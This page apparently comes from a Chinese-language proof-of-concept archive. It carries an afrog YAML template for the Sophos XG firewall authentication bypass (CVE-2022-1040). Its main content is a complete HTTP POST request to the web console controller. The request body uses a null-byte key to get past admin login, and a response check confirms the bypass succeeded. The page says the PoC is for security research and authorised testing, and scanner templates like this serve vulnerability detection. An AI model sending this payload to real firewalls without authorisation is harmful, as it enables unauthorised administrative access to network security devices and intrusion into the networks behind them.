---
title: 'sophos-xg115w-firewall-mr-10-authentication: Sophos XG115w Firewall 17.0.10 MR-10 - Authentication Bypass'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Sophos XG115w Firewall
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/sophos-xg115w-firewall-mr-10-authentication.yaml
biupoc_url: https://poc.biu.life/ti/9SUYwiOE3d41AktXhpXyZVw1IHZK6sa-ampkTdcaI7hE3g-0hFjTqys80ByS3ZACisqDW6LmXumJAOJ5AV1AOUijJ-vm_u499Bo72bNkJSeynN1KHqelhXCMIe-ljqUB2VyI0JHd9wGsfDU
references:
- https://www.exploit-db.com/exploits/51006
- https://nvd.nist.gov/vuln/detail/CVE-2022-1040
- https://www.sophos.com/en-us/security-advisories/sophos-sa-20220325-sfos-rce
- https://www.zero-day.cz/database/694/
- https://packetstormsecurity.com/files/168046/Sophos-XG115w-Firewall-17.0.10-MR-10-Authentication-Bypass.html
- https://github.com/advisories/GHSA-9gcv-6rm7-vw3w
- https://blog.viettelcybersecurity.com/cve-2022-1040-sophos-xg-firewall-authentication-bypass/
- https://www.sentinelone.com/vulnerability-database/cve-2022-1040/
---

# sophos-xg115w-firewall-mr-10-authentication: Sophos XG115w Firewall 17.0.10 MR-10 - Authentication Bypass

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9SUYwiOE3d41AktXhpXyZVw1IHZK6sa-ampkTdcaI7hE3g-0hFjTqys80ByS3ZACisqDW6LmXumJAOJ5AV1AOUijJ-vm_u499Bo72bNkJSeynN1KHqelhXCMIe-ljqUB2VyI0JHd9wGsfDU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Sophos XG115w Firewall
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

此漏洞允许攻击者通过绕过身份验证获得对防火墙管理空间的未经授权的访问。

## PoC

```yaml
id: sophos-xg115w-firewall-mr-10-authentication
info:
  name: Sophos XG115w Firewall 17.0.10 MR-10 - Authentication Bypass
  author: Aryan Chehreghani
  severity: high
  verified: true
  description: 此漏洞允许攻击者通过绕过身份验证获得对防火墙管理空间的未经授权的访问。
  reference:
    - https://www.exploit-db.com/exploits/51006

set:
  hosturl: request.url
rules:
  r0:
    request:
      method: POST
      path: /webconsole/Controller
      headers:
        Cookie: JSESSIONID=c893loesu9tnlvkq53hy1jiq103
        Accept: text/plain, */*; q=0.01
        Accept-Language: en-US,en;q=0.5
        Accept-Encoding: gzip, deflate
        X-Requested-With: XMLHttpRequest
        Origin: "{{hosturl}}"
        Referer: "{{hosturl}}/webconsole/webpages/login.jsp"
        Sec-Fetch-Dest: empty
        Sec-Fetch-Mode: cors
        Sec-Fetch-Site: same-origin
        Te: trailers
      body: |
        mode=151&json={"username"%3a"admin","password"%3a"somethingnotpassword","languageid"%3a"1","browser"%3a"Chrome_101","accessaction"%3a1,+"mode\u0000ef"%3a716}&__RequestType=ajax&t=1653896534066
    expression: response.status == 200 && response.body.bcontains(b'{"redirectionURL":') && response.body.bcontains(b'"/webpages/index.jsp"') && response.body.bcontains(b'"status":')
expression: r0()
```

独立文件：[`pocs/2025/2025_sophos-xg115w-firewall-mr-10-authentication-sophos-xg115w-firewall-17-0-10-mr-10-authentic.yaml`](../../pocs/2025/2025_sophos-xg115w-firewall-mr-10-authentication-sophos-xg115w-firewall-17-0-10-mr-10-authentic.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/sophos-xg115w-firewall-mr-10-authentication.yaml
- https://www.exploit-db.com/exploits/51006
- https://nvd.nist.gov/vuln/detail/CVE-2022-1040
- https://www.sophos.com/en-us/security-advisories/sophos-sa-20220325-sfos-rce
- https://www.zero-day.cz/database/694/
- https://packetstormsecurity.com/files/168046/Sophos-XG115w-Firewall-17.0.10-MR-10-Authentication-Bypass.html
- https://github.com/advisories/GHSA-9gcv-6rm7-vw3w
- https://blog.viettelcybersecurity.com/cve-2022-1040-sophos-xg-firewall-authentication-bypass/
- https://www.sentinelone.com/vulnerability-database/cve-2022-1040/
